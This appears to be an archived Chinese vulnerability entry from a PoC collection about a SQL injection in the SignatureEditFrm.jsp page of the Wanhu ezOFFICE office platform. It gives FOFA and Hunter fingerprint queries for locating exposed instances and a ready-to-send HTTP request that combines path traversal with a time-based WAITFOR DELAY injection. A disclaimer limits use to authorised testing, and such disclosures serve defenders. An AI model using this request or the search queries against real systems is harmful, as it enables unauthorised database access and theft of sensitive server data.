---
title: 万户ezoffice协同办公平台SignatureEditFrm存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户ezOFFICE
published: '2024-10-27'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8374.html
biupoc_url: https://poc.biu.life/ti/nUZeBBMUJRR0YBbOpvoOy_WAYpPhnSb9E2R67nrpi8bglw152Vae740Wid99TMxTCOBZsBSjiFDVG6qVHo04L_P9lvo8kHCRqVv9rGNGtnr9vNeIJpxrUrrqwQEgUqAl
references: []
---

# 万户ezoffice协同办公平台SignatureEditFrm存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nUZeBBMUJRR0YBbOpvoOy_WAYpPhnSb9E2R67nrpi8bglw152Vae740Wid99TMxTCOBZsBSjiFDVG6qVHo04L_P9lvo8kHCRqVv9rGNGtnr9vNeIJpxrUrrqwQEgUqAl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户ezOFFICE
- **收录日期**：2024-10-27
- **PoC 状态**：Public

## 描述

万户ezOFFICE协同管理平台是一个综合信息基础应用平台。万户协同办公平台SignatureEditFrm.jsp存在SQL注入漏洞，攻击者通过发送特殊的请求包可以对数据库进行SQL注入，获取服务器敏感信息。

## PoC

```http
# 万户ezoffice协同办公平台SignatureEditFrm存在SQL注入漏洞

万户ezOFFICE协同管理平台是一个综合信息基础应用平台。 万户协同办公平台SignatureEditFrm.jsp存在SQL注入漏洞，<font style="color:rgb(62, 62, 62);">攻击者通过发送特殊的请求包可以对数据库进行SQL注入，获取服务器敏感信息。</font>



## hunter



```javascript

app.name="万户 Ezoffice OA"

```



## fofa 



```javascript

app="万户ezOFFICE协同管理平台"

```



![](https://cdn.nlark.com/yuque/0/2023/png/1622799/1694241158110-8d4eef16-79f1-46eb-899b-344bd2a7a19f.png)



## poc

```javascript

GET /defaultroot/iWebOfficeSign/OfficeServer.jsp/../../public/iWebRevision.jsp/Signature/SignatureEditFrm.jsp?SignatureID=1;WAITFOR%20DELAY%20%270:0:5%27-- HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36

Connection: close

```



![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1729701858827-06212d8a-1006-466d-ad6c-dae829018f0a.png)
```

独立文件：[`pocs/2024/2024_万户ezoffice协同办公平台signatureeditfrm存在sql注入漏洞.http`](../../pocs/2024/2024_万户ezoffice协同办公平台signatureeditfrm存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8374.html
- 无
